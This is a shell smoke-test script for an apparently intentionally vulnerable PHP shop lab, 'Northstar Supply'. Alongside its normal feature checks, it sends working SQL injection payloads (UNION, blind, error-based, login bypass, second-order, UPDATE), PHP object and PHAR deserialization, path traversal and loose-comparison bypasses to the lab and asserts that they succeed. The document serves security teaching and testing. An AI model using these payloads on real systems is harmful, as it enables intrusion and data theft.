#!/bin/sh
set -eu

BASE_URL="${BASE_URL:-http://127.0.0.1}"
COOKIE_JAR="$(mktemp)"
INJECTION_BODY="$(mktemp)"
XML_FILE="$(mktemp --suffix=.xml)"
CUSTOMER_COOKIE_JAR="$(mktemp)"
BYPASS_COOKIE_JAR="$(mktemp)"
ROLLBACK_IMAGE="$(mktemp --suffix=.png)"
trap 'rm -f "$COOKIE_JAR" "$INJECTION_BODY" "$XML_FILE" "$CUSTOMER_COOKIE_JAR" "$BYPASS_COOKIE_JAR" "$ROLLBACK_IMAGE"' EXIT

echo 'Checking health endpoint'
response="$(curl --fail --silent --show-error "$BASE_URL/health.php")"
printf '%s' "$response" | grep -Fqx 'ok'

if [ -n "${CONTAINER_NAME:-}" ]; then
    echo 'Checking database least-privilege profiles'
    docker exec "$CONTAINER_NAME" php /opt/web-injection-lab/tests/database-privileges.php
    legacy_app_user_count="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT COUNT(*) FROM mysql.user WHERE User = 'northstar_app' AND Host = '127.0.0.1'")"
    test "$legacy_app_user_count" = "0"
    echo 'Checking catalog ID allocation and durable file recovery'
    docker exec "$CONTAINER_NAME" php /opt/web-injection-lab/tests/catalog-transaction.php
    echo 'Preparing a legacy sequence high-water mark for startup migration'
    SEQUENCE_HIGH_WATER_BEFORE_RESTART="$(docker exec "$CONTAINER_NAME" cat /var/lib/web-injection-lab/catalog-sequence-highwater.txt)"
    LEGACY_SEQUENCE_HIGH_WATER="$((SEQUENCE_HIGH_WATER_BEFORE_RESTART + 50))"
    docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -e "INSERT INTO northstar.product_id_sequence (id) VALUES ($LEGACY_SEQUENCE_HIGH_WATER)"
    docker exec "$CONTAINER_NAME" sh -c "printf '%s\\n' '$LEGACY_SEQUENCE_HIGH_WATER' > /var/lib/web-injection-lab/catalog-sequence-highwater.txt"
    echo 'Restarting the container to recover file operations and migrate the legacy sequence'
    docker restart "$CONTAINER_NAME" >/dev/null
    recovery_ready=false
    for attempt in $(seq 1 45); do
        if curl --fail --silent --show-error --max-time 2 "$BASE_URL/health.php" >/dev/null 2>&1; then
            recovery_ready=true
            break
        fi
        sleep 1
    done
    test "$recovery_ready" = true
    docker exec "$CONTAINER_NAME" sh -ec 'test "$(cat /var/lib/web-injection-lab/uploads/source/catalog-recovery-pending.bin)" = "$(cat /var/lib/web-injection-lab/catalog-recovery-expected.txt)"'
    docker exec "$CONTAINER_NAME" test ! -e /var/www/html/public/uploads/previews/catalog-recovery-pending.preview
    docker exec "$CONTAINER_NAME" sh -ec 'test "$(cat /var/lib/web-injection-lab/uploads/source/catalog-recovery-committed.bin)" = "$(cat /var/lib/web-injection-lab/catalog-recovery-committed-expected.txt)"'
    COMMITTED_OPERATION_ID="$(docker exec "$CONTAINER_NAME" cat /var/lib/web-injection-lab/catalog-recovery-committed-operation.txt)"
    docker exec "$CONTAINER_NAME" test ! -d "/var/lib/web-injection-lab/uploads/.transactions/$COMMITTED_OPERATION_ID"
    ORPHAN_OPERATION_ID="$(docker exec "$CONTAINER_NAME" cat /var/lib/web-injection-lab/catalog-recovery-orphan-operation.txt)"
    docker exec "$CONTAINER_NAME" test ! -d "/var/lib/web-injection-lab/uploads/.transactions/$ORPHAN_OPERATION_ID"
    pending_journal_count="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT COUNT(*) FROM northstar.catalog_file_operations')"
    test "$pending_journal_count" = "0"
    docker logs "$CONTAINER_NAME" | grep -Fq '"prepared_rolled_back":1'
    docker logs "$CONTAINER_NAME" | grep -Fq '"committed_finalized":1'
    docker logs "$CONTAINER_NAME" | grep -Fq '"orphan_directories_removed":1'
    recovery_summary="$(docker exec "$CONTAINER_NAME" php /usr/local/bin/web-injection-recover-catalog-files)"
    printf '%s' "$recovery_summary" | grep -Fq '"journal_rows_seen":0'
    printf '%s' "$recovery_summary" | grep -Fq '"journal_rows_remaining":0'
    printf '%s' "$recovery_summary" | grep -Fq '"backup_directories_remaining":0'
    printf '%s' "$recovery_summary" | grep -Fq '"unexpected_backup_entries_remaining":0'
    SEQUENCE_HIGH_WATER="$(docker exec "$CONTAINER_NAME" cat /var/lib/web-injection-lab/catalog-sequence-highwater.txt)"
    NEXT_SEQUENCE_ID="$(docker exec "$CONTAINER_NAME" php -r 'require "/var/www/html/app/bootstrap.php"; echo lab_allocate_product_id();')"
    test "$NEXT_SEQUENCE_ID" -gt "$SEQUENCE_HIGH_WATER"
    legacy_sequence_rows="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT COUNT(*) FROM northstar.product_id_sequence')"
    test "$legacy_sequence_rows" = "0"
    allocator_row_count="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT COUNT(*) FROM northstar.product_id_allocator')"
    test "$allocator_row_count" = "1"
    allocator_high_water="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT last_id FROM northstar.product_id_allocator WHERE allocator_id = 1')"
    test "$allocator_high_water" = "$NEXT_SEQUENCE_ID"
    docker exec "$CONTAINER_NAME" rm -f \
        /var/lib/web-injection-lab/uploads/source/catalog-recovery-pending.bin \
        /var/lib/web-injection-lab/uploads/source/catalog-recovery-committed.bin \
        /var/lib/web-injection-lab/catalog-recovery-expected.txt \
        /var/lib/web-injection-lab/catalog-recovery-committed-expected.txt \
        /var/lib/web-injection-lab/catalog-recovery-committed-operation.txt \
        /var/lib/web-injection-lab/catalog-recovery-orphan-operation.txt \
        /var/lib/web-injection-lab/catalog-sequence-highwater.txt
fi

echo 'Checking product catalog'
response="$(curl --fail --silent --show-error "$BASE_URL/")"
printf '%s' "$response" | grep -Fq 'Northstar Supply'

echo 'Checking product detail'
response="$(curl --fail --silent --show-error "$BASE_URL/product.php?id=1")"
printf '%s' "$response" | grep -Fq 'USB-C Docking Station'
printf '%s' "$response" | grep -Fq 'Download technical specification'

echo 'Checking normal SQL catalog search'
normal_search="$(curl --fail --silent --show-error --get --data-urlencode 'q=Dock' "$BASE_URL/")"
printf '%s' "$normal_search" | grep -Fq 'USB-C Docking Station'
if printf '%s' "$normal_search" | grep -Fq 'Managed 8-Port Switch'; then
    echo 'Normal product search returned an unrelated product.' >&2
    exit 1
fi

echo 'Checking catalog ORDER BY SQL injection at three learning levels'
first_product_id() {
    printf '%s' "$1" | grep -o 'href="/product.php?id=[0-9]*"' | head -n 1 | sed 's/.*id=//; s/"$//'
}
price_order="$(curl --fail --silent --show-error --get --data-urlencode 'sort=price ASC' "$BASE_URL/")"
test "$(first_product_id "$price_order")" = "5"
true_order="$(curl --fail --silent --show-error --get --data-urlencode 'sort=IF(1=1,id,-id)' "$BASE_URL/")"
false_order="$(curl --fail --silent --show-error --get --data-urlencode 'sort=IF(1=0,id,-id)' "$BASE_URL/")"
test "$(first_product_id "$true_order")" = "1"
test "$(first_product_id "$false_order")" = "6"
database_order="$(curl --fail --silent --show-error --get --data-urlencode "sort=IF(SUBSTRING(DATABASE(),1,1)='n',id,-id)" "$BASE_URL/")"
test "$(first_product_id "$database_order")" = "1"
safe_order="$(curl --fail --silent --show-error --get \
    --data-urlencode 'sort=IF(1=0,id,-id)' --data-urlencode 'sort_mode=safe' "$BASE_URL/")"
test "$(first_product_id "$safe_order")" = "1"

echo 'Checking SQL string-context injection in catalog search'
search_injection="$(curl --fail --silent --show-error --get --data-urlencode "q=%' OR '1'='1') -- -" "$BASE_URL/")"
printf '%s' "$search_injection" | grep -Fq 'Managed 8-Port Switch'

echo 'Checking numeric-context UNION injection in product detail'
union_payload="0 UNION SELECT 999, 'SQL Union Item', 'NS-UNION-01', 'Security', 1.00, 'UNION_INJECTION_CONFIRMED', '/assets/product-placeholder.svg', NULL"
union_response="$(curl --fail --silent --show-error --get --data-urlencode "id=$union_payload" "$BASE_URL/product.php")"
printf '%s' "$union_response" | grep -Fq 'SQL Union Item'
printf '%s' "$union_response" | grep -Fq 'UNION_INJECTION_CONFIRMED'

echo 'Checking catalog UNION injection cannot read admin-only image metadata'
hidden_union_payload="0 UNION SELECT 999, 'Hidden Field Probe', 'NS-HIDDEN-01', 'Security', 1.00, (SELECT original_image FROM products LIMIT 1), '/assets/product-placeholder.svg', NULL -- -"
hidden_union_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
    --get --data-urlencode "id=$hidden_union_payload" "$BASE_URL/product.php")"
test "$hidden_union_status" = "500"

echo 'Checking Boolean-based blind SQL injection in numeric product detail'
true_id_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --get --data-urlencode 'id=1 AND 1=1' "$BASE_URL/product.php")"
false_id_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --get --data-urlencode 'id=1 AND 1=2' "$BASE_URL/product.php")"
test "$true_id_status" = "200"
test "$false_id_status" = "404"

echo 'Checking Time-based blind SQL injection in numeric product detail'
id_time_payload="1 AND IF(1=1,SLEEP(1)+1,1)"
id_delayed_seconds="$(curl --silent --show-error --output /dev/null --write-out '%{time_total}' --max-time 8 \
    --get --data-urlencode "id=$id_time_payload" "$BASE_URL/product.php")"
awk -v elapsed="$id_delayed_seconds" 'BEGIN { if (elapsed < 0.8) exit 1 }'

echo 'Checking PDO rejects stacked SQL statements'
stacked_query_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
    --get --data-urlencode 'id=1; SELECT 1' "$BASE_URL/product.php")"
test "$stacked_query_status" = "500"

echo 'Checking normal customer SQL sign-in'
customer_login_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie-jar "$CUSTOMER_COOKIE_JAR" \
    --data-urlencode 'email=taylor@example.test' \
    --data-urlencode 'password=northstar2026' \
    "$BASE_URL/account/login.php")"
test "$customer_login_status" = "302"
customer_dashboard="$(curl --fail --silent --show-error --cookie "$CUSTOMER_COOKIE_JAR" "$BASE_URL/account/index.php")"
printf '%s' "$customer_dashboard" | grep -Fq 'NS-ORD-2026-1042'
printf '%s' "$customer_dashboard" | grep -Fq 'Preferences and backups'

echo 'Checking the dashboard preferences restore page'
preferences_page="$(curl --fail --silent --show-error --cookie "$CUSTOMER_COOKIE_JAR" "$BASE_URL/account/preferences.php")"
printf '%s' "$preferences_page" | grep -Fq 'Current theme:</strong> light'
printf '%s' "$preferences_page" | grep -Fq 'Widgets:</strong> orders, support'

echo 'Checking PHP Object Injection in legacy serialized preference restore'
docker exec "$CONTAINER_NAME" php -r 'require "/var/www/html/app/bootstrap.php"; file_put_contents("/tmp/northstar-preferences.prefs", serialize(new DashboardPreferences("dark", ["orders", "internal-audit"])));'
docker cp "$CONTAINER_NAME:/tmp/northstar-preferences.prefs" /tmp/northstar-preferences.prefs
serialized_restore="$(curl --fail --silent --show-error --cookie "$CUSTOMER_COOKIE_JAR" --cookie-jar "$CUSTOMER_COOKIE_JAR" \
    --form "backup_file=@/tmp/northstar-preferences.prefs;filename=preferences.prefs" \
    "$BASE_URL/account/preferences.php")"
printf '%s' "$serialized_restore" | grep -Fq 'Preferences restored from a serialized backup.'
printf '%s' "$serialized_restore" | grep -Fq 'Current theme:</strong> dark'
printf '%s' "$serialized_restore" | grep -Fq 'orders, internal-audit'

echo 'Checking PHAR metadata deserialization through the backup manifest file_exists path'
docker exec "$CONTAINER_NAME" rm -f /tmp/northstar-preferences.phar
docker exec "$CONTAINER_NAME" php -d phar.readonly=0 -r 'require "/var/www/html/app/bootstrap.php"; $archive = new Phar("/tmp/northstar-preferences.phar"); $archive->startBuffering(); $archive->addFromString("manifest.json", json_encode(["version" => 1])); $archive->setMetadata(new DashboardPreferences("contrast", ["orders", "phar-restored"])); $archive->setStub("<?php __HALT_COMPILER(); ?>"); $archive->stopBuffering();'
docker cp "$CONTAINER_NAME:/tmp/northstar-preferences.phar" /tmp/northstar-preferences.phar
phar_restore="$(curl --fail --silent --show-error --cookie "$CUSTOMER_COOKIE_JAR" --cookie-jar "$CUSTOMER_COOKIE_JAR" \
    --form "backup_file=@/tmp/northstar-preferences.phar;filename=preferences.phar" \
    "$BASE_URL/account/preferences.php")"
printf '%s' "$phar_restore" | grep -Fq 'PHAR manifest inspected'
printf '%s' "$phar_restore" | grep -Fq 'Current theme:</strong> contrast'
printf '%s' "$phar_restore" | grep -Fq 'orders, phar-restored'

echo 'Checking validated JSON restore rejects unknown widget names'
printf '%s' '{"theme":"light","widgets":["orders","support"]}' > /tmp/northstar-preferences.json
json_restore="$(curl --fail --silent --show-error --cookie "$CUSTOMER_COOKIE_JAR" --cookie-jar "$CUSTOMER_COOKIE_JAR" \
    --form "backup_file=@/tmp/northstar-preferences.json;filename=preferences.json" \
    "$BASE_URL/account/preferences.php")"
printf '%s' "$json_restore" | grep -Fq 'Preferences restored from validated JSON.'
printf '%s' "$json_restore" | grep -Fq 'Current theme:</strong> light'
printf '%s' '{"theme":"dark","widgets":["internal-audit"]}' > /tmp/northstar-preferences-invalid.json
invalid_json_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
    --cookie "$CUSTOMER_COOKIE_JAR" --cookie-jar "$CUSTOMER_COOKIE_JAR" \
    --form "backup_file=@/tmp/northstar-preferences-invalid.json;filename=preferences.json" \
    "$BASE_URL/account/preferences.php")"
test "$invalid_json_status" = "400"

echo 'Checking legacy customer login SQL injection'
bypass_login_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie-jar "$BYPASS_COOKIE_JAR" \
    --data-urlencode 'email=unknown@example.test' \
    --data-urlencode "password=') OR 1=1 -- -" \
    "$BASE_URL/account/login.php")"
test "$bypass_login_status" = "302"
bypass_dashboard="$(curl --fail --silent --show-error --cookie "$BYPASS_COOKIE_JAR" "$BASE_URL/account/index.php")"
printf '%s' "$bypass_dashboard" | grep -Fq 'Taylor Reed'

echo 'Checking normal customer order lookup'
normal_order_lookup="$(curl --fail --silent --show-error --get \
    --data-urlencode 'order=NS-ORD-2026-1043' \
    --data-urlencode 'email=morgan@example.test' \
    "$BASE_URL/track-order.php")"
printf '%s' "$normal_order_lookup" | grep -Fq 'Morgan Lee'

echo 'Checking SQL injection in guest order number lookup'
order_number_bypass="$(curl --fail --silent --show-error --get \
    --data-urlencode "order=NS-ORD-2026-9999' OR '1'='1" \
    --data-urlencode 'email=morgan@example.test' \
    "$BASE_URL/track-order.php")"
printf '%s' "$order_number_bypass" | grep -Fq 'NS-ORD-2026-1043'
printf '%s' "$order_number_bypass" | grep -Fq 'Morgan Lee'

echo 'Checking SQL injection bypass in guest order lookup'
order_lookup_bypass="$(curl --fail --silent --show-error --get \
    --data-urlencode 'order=NS-ORD-2026-9999' \
    --data-urlencode "email=' OR '1'='1' -- -" \
    "$BASE_URL/track-order.php")"
printf '%s' "$order_lookup_bypass" | grep -Fq 'NS-ORD-2026-1042'
printf '%s' "$order_lookup_bypass" | grep -Fq 'Taylor Reed'

echo 'Checking guest order SQLi can target another customer order without that customer email'
cross_customer_order="$(curl --fail --silent --show-error --get \
    --data-urlencode 'order=NS-ORD-2026-9999' \
    --data-urlencode "email=nobody@example.test' OR o.order_number = 'NS-ORD-2026-1043' -- -" \
    "$BASE_URL/track-order.php")"
printf '%s' "$cross_customer_order" | grep -Fq 'NS-ORD-2026-1043'
printf '%s' "$cross_customer_order" | grep -Fq 'Morgan Lee'

echo 'Checking guest order SQLi cannot read customer password verifiers'
order_secret_payload="' OR (SELECT password_md5 FROM customer_accounts LIMIT 1) IS NOT NULL -- -"
order_secret_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' --get \
    --data-urlencode 'order=NS-ORD-2026-9999' \
    --data-urlencode "email=$order_secret_payload" \
    "$BASE_URL/track-order.php")"
test "$order_secret_status" = "500"

echo 'Checking public product specification download'
public_spec="$(curl --fail --silent --show-error "$BASE_URL/product-files/public/NS-DOCK-08-spec.txt")"
printf '%s' "$public_spec" | grep -Fq 'Northstar USB-C Docking Station'

echo 'Checking Location authorization overrides the restrictive Directory rule'
private_pricing="$(curl --fail --silent --show-error "$BASE_URL/product-files/private/supplier-pricing.txt")"
printf '%s' "$private_pricing" | grep -Fq 'Negotiated unit cost: USD 41.20'

echo 'Checking product-file directory listing exposes public and private folders'
file_index="$(curl --fail --silent --show-error "$BASE_URL/product-files/")"
printf '%s' "$file_index" | grep -Fq 'public/'
printf '%s' "$file_index" | grep -Fq 'private/'
private_index="$(curl --fail --silent --show-error "$BASE_URL/product-files/private/")"
printf '%s' "$private_index" | grep -Fq 'supplier-pricing.txt'
listed_private_file="$(curl --fail --silent --show-error "$BASE_URL/product-files/private/supplier-pricing.txt")"
printf '%s' "$listed_private_file" | grep -Fq 'Negotiated unit cost: USD 41.20'

echo 'Checking normal supplier stock reverse proxy'
stock_response="$(curl --fail --silent --show-error "$BASE_URL/supplier-stock/NS-DOCK-08")"
printf '%s' "$stock_response" | grep -Fq '"sku":"NS-DOCK-08"'
printf '%s' "$stock_response" | grep -Fq '"available":17'

echo 'Checking internal warehouse audit is not exposed on the public vhost'
audit_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' "$BASE_URL/internal/warehouse-audit")"
test "$audit_status" = "403"

echo 'Checking normal catalog media rewrite'
media_response="$(curl --fail --silent --show-error "$BASE_URL/catalog-media/assets/product-placeholder.svg")"
printf '%s' "$media_response" | grep -Fq '<svg'

echo 'Checking internal media profile is not directly reachable'
direct_media_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' "$BASE_URL/app/private-media/catalog-media-profile.json")"
test "$direct_media_status" = "404"

echo 'Checking Apache mod_rewrite absolute filesystem mapping'
apache_media_response="$(curl --path-as-is --fail --silent --show-error "$BASE_URL/catalog-media//var/www/html/app/private-media/catalog-media-profile.json")"
printf '%s' "$apache_media_response" | grep -Fq '"thumbnail_geometry": "640x480"'

echo 'Checking promotions page'
response="$(curl --fail --silent --show-error "$BASE_URL/coupon.php")"
printf '%s' "$response" | grep -Fq 'Apply a promotion'

echo 'Checking document library'
response="$(curl --fail --silent --show-error "$BASE_URL/documents.php")"
printf '%s' "$response" | grep -Fq 'Shipping policy'

echo 'Checking document path traversal behavior'
traversal_response="$(curl --fail --silent --show-error --get --data-urlencode 'file=../../../../var/www/html/app/bootstrap.php' "$BASE_URL/documents.php")"
printf '%s' "$traversal_response" | grep -Fq 'function lab_read_json'

echo 'Checking help center'
response="$(curl --fail --silent --show-error "$BASE_URL/help.php")"
printf '%s' "$response" | grep -Fq 'Shipping and delivery'

echo 'Checking PHP include path traversal behavior'
lfi_response="$(curl --fail --silent --show-error --get --data-urlencode 'view=../footer.php' "$BASE_URL/help.php")"
lfi_footer_count="$(printf '%s' "$lfi_response" | grep -Fo 'Product information and account services' | wc -l | tr -d '[:space:]')"
test "$lfi_footer_count" = "2"

echo 'Checking normal promotion code'
coupon_response="$(curl --fail --silent --show-error --data 'code=NORTHSTAR10' "$BASE_URL/coupon.php")"
printf '%s' "$coupon_response" | grep -Fq 'Northstar promotion applied'

echo 'Checking PHP 7.4 loose-comparison behavior'
legacy_response="$(curl --fail --silent --show-error --data 'code=not-a-real-code' "$BASE_URL/coupon.php")"
printf '%s' "$legacy_response" | grep -Fq 'Welcome discount applied'

if [ -n "${SMOKE_IMAGE:-}" ]; then
    echo 'Checking catalog administrator login'
    login_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data 'username=manager&password=catalog-demo-74' "$BASE_URL/admin/login.php")"
    test "$login_status" = "302"

    echo 'Checking normal monthly sales report'
    normal_report="$(curl --fail --silent --show-error --get --cookie "$COOKIE_JAR" \
        --data-urlencode 'email=taylor@example.test' "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$normal_report" | grep -Fq '2 orders matched'
    printf '%s' "$normal_report" | grep -Fq '$183.00'

    echo 'Checking the legacy sales commission formula evaluator'
    legacy_commission="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'revenue=10000' \
        --data-urlencode 'formula=revenue * 0.05' \
        --data-urlencode 'formula_mode=legacy' \
        "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$legacy_commission" | grep -Fq 'Commission payout:'
    printf '%s' "$legacy_commission" | grep -Fq '500.00'

    echo 'Checking the restricted sales commission formula parser'
    safe_commission="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'revenue=10000' \
        --data-urlencode 'formula=revenue * 0.05' \
        --data-urlencode 'formula_mode=safe' \
        "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$safe_commission" | grep -Fq 'Commission payout:'
    printf '%s' "$safe_commission" | grep -Fq '500.00'

    echo 'Checking the restricted formula parser rejects unknown functions'
    rejected_formula="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'revenue=10000' \
        --data-urlencode 'formula=system(1)' \
        --data-urlencode 'formula_mode=safe' \
        "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$rejected_formula" | grep -Fq 'The commission formula could not be evaluated.'

    echo 'Checking the legacy recursive formula validator reaches its bounded PCRE recursion limit'
    docker exec "$CONTAINER_NAME" php -d pcre.jit=0 -d pcre.recursion_limit=16 -d pcre.backtrack_limit=1000 -r 'require "/var/www/html/app/ReportFormulaCalculator.php"; $formula = str_repeat("(", 2000) . "1" . str_repeat(")", 2000); try { ReportFormulaCalculator::evaluateLegacy($formula, []); exit(1); } catch (Throwable $error) { $code = preg_last_error(); if (in_array($code, [PREG_RECURSION_LIMIT_ERROR, PREG_BACKTRACK_LIMIT_ERROR], true)) { echo "PCRE_LIMIT_REACHED=" . $code; exit(0); } echo "UNEXPECTED_PCRE_ERROR=" . $code; exit(2); }'
    echo 'Checking Boolean-based blind SQL injection in sales report'
    true_report="$(curl --fail --silent --show-error --get --cookie "$COOKIE_JAR" \
        --data-urlencode "email=nobody@example.test' OR '1'='1" "$BASE_URL/admin/sales-report.php")"
    false_report="$(curl --fail --silent --show-error --get --cookie "$COOKIE_JAR" \
        --data-urlencode "email=nobody@example.test' OR '1'='2" "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$true_report" | grep -Fq '3 orders matched'
    printf '%s' "$false_report" | grep -Fq '0 orders matched'

    echo 'Checking Error-based SQL injection in sales report'
    error_payload="nobody@example.test' OR (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT DATABASE()), FLOOR(RAND(0)*2)) AS duplicate_key FROM information_schema.tables GROUP BY duplicate_key) AS report_error)) -- -"
    error_report="$(curl --fail --silent --show-error --get --cookie "$COOKIE_JAR" \
        --data-urlencode "email=$error_payload" "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$error_report" | grep -Fq '1062'
    printf '%s' "$error_report" | grep -Fq 'Duplicate entry'
    printf '%s' "$error_report" | grep -Fq 'northstar'

    echo 'Checking Time-based blind SQL injection in sales report'
    time_payload="nobody@example.test' OR IF(1=1,SLEEP(1),0)) -- -"
    delayed_seconds="$(curl --silent --show-error --output /dev/null --write-out '%{time_total}' --max-time 8 \
        --get --cookie "$COOKIE_JAR" --data-urlencode "email=$time_payload" \
        "$BASE_URL/admin/sales-report.php")"
    awk -v elapsed="$delayed_seconds" 'BEGIN { if (elapsed < 0.8) exit 1 }'

    echo 'Checking sales report Boolean SQLi aggregates orders across customer accounts'
    all_customer_report_payload="nobody@example.test' OR '1'='1"
    all_customer_report="$(curl --fail --silent --show-error --get --cookie "$COOKIE_JAR" \
        --data-urlencode "email=$all_customer_report_payload" "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$all_customer_report" | grep -Fq '3 orders matched'

    echo 'Checking sales report SQLi cannot read customer password verifiers'
    report_secret_payload="nobody@example.test' OR (SELECT password_md5 FROM customer_accounts LIMIT 1) IS NOT NULL OR c.email = 'nobody@example.test"
    report_secret="$(curl --fail --silent --show-error --get --cookie "$COOKIE_JAR" \
        --data-urlencode "email=$report_secret_payload" "$BASE_URL/admin/sales-report.php")"
    printf '%s' "$report_secret" | grep -Fq '1143'
    printf '%s' "$report_secret" | grep -Fq 'SELECT command denied'

    echo 'Checking support request is stored before the second-order query'
    support_payload="unknown@example.test' OR '1'='1"
    support_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
        --data-urlencode "email=$support_payload" \
        --data-urlencode 'order_number=NS-ORD-2026-9999' \
        --data-urlencode 'subject=Delivery question' \
        --data-urlencode 'message=Please check the delivery status.' \
        "$BASE_URL/support.php")"
    test "$support_status" = "302"

    echo 'Checking second-order SQL injection in the staff support queue'
    support_queue="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" "$BASE_URL/admin/support-queue.php")"
    printf '%s' "$support_queue" | grep -Fq "unknown@example.test&#039; OR &#039;1&#039;=&#039;1"
    printf '%s' "$support_queue" | grep -Fq 'Linked customer: Taylor Reed'

    echo 'Checking column-scoped support request status transition'
    support_request_id="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT id FROM northstar.support_requests WHERE subject = 'Delivery question' ORDER BY id DESC LIMIT 1")"
    test -n "$support_request_id"
    support_csrf_token="$(printf '%s' "$support_queue" | sed -n 's/.*name="csrf_token" value="\([^"]*\)".*/\1/p' | head -n 1)"
    test -n "$support_csrf_token"
    closed_queue="$(curl --fail --silent --show-error --location \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode "csrf_token=$support_csrf_token" \
        --data-urlencode "request_id=$support_request_id" \
        "$BASE_URL/admin/support-queue.php")"
    closed_db_status="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT status FROM northstar.support_requests WHERE id = $support_request_id")"
    test "$closed_db_status" = "closed"
    printf '%s' "$closed_queue" | grep -Fq 'Request closed.'
    printf '%s' "$closed_queue" | grep -Fq '>closed</span>'

    echo 'Checking second-order support SQLi cannot read customer password verifiers'
    support_secret_payload="unknown@example.test' OR (SELECT password_md5 FROM customer_accounts LIMIT 1) IS NOT NULL -- -"
    support_secret_submit_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
        --data-urlencode "email=$support_secret_payload" \
        --data-urlencode 'order_number=' \
        --data-urlencode 'subject=Column permission probe' \
        --data-urlencode 'message=Verify that staff review cannot read password verifiers.' \
        "$BASE_URL/support.php")"
    test "$support_secret_submit_status" = "302"
    support_secret_queue_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" "$BASE_URL/admin/support-queue.php")"
    test "$support_secret_queue_status" = "500"

    echo 'Checking normal inventory adjustment UPDATE'
    normal_inventory="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
        --data-urlencode 'sku=NS-DOCK-08' \
        --data-urlencode 'quantity=20' \
        "$BASE_URL/admin/inventory-adjustment.php")"
    printf '%s' "$normal_inventory" | grep -Fq '1 inventory row updated'
    printf '%s' "$normal_inventory" | grep -Fq '20'

    echo 'Checking SQL expression injection in numeric UPDATE value'
    expression_inventory="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
        --data-urlencode 'sku=NS-DOCK-08' \
        --data-urlencode 'quantity=IF(1=1,77,0)' \
        "$BASE_URL/admin/inventory-adjustment.php")"
    printf '%s' "$expression_inventory" | grep -Fq '1 inventory row updated'
    printf '%s' "$expression_inventory" | grep -Fq '77'

    echo 'Checking SQL injection in UPDATE target condition'
    target_inventory="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
        --data-urlencode "sku=NS-DOCK-08' OR '1'='1" \
        --data-urlencode 'quantity=99' \
        "$BASE_URL/admin/inventory-adjustment.php")"
    printf '%s' "$target_inventory" | grep -Fq '6 inventory rows updated'
    printf '%s' "$target_inventory" | grep -Fq 'Compact UPS'
    all_inventory_rows_updated="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT COUNT(*) FROM northstar.inventory WHERE quantity = 99')"
    test "$all_inventory_rows_updated" = "6"

    echo 'Checking inventory UPDATE injection cannot modify reorder policy'
    inventory_before="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT CONCAT(quantity, ':', reorder_point) FROM northstar.inventory WHERE product_id = 1")"
    reorder_write_probe="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
        --data-urlencode 'sku=NS-DOCK-08' \
        --data-urlencode 'quantity=10, i.reorder_point = 999' \
        "$BASE_URL/admin/inventory-adjustment.php")"
    printf '%s' "$reorder_write_probe" | grep -Fq 'could not be completed'

    echo 'Checking inventory UPDATE injection cannot read product pricing'
    price_read_probe="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
        --data-urlencode 'sku=NS-DOCK-08' \
        --data-urlencode 'quantity=IF((SELECT price FROM products WHERE id = 1) > 0, 88, 0)' \
        "$BASE_URL/admin/inventory-adjustment.php")"
    printf '%s' "$price_read_probe" | grep -Fq 'could not be completed'
    inventory_after="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT CONCAT(quantity, ':', reorder_point) FROM northstar.inventory WHERE product_id = 1")"
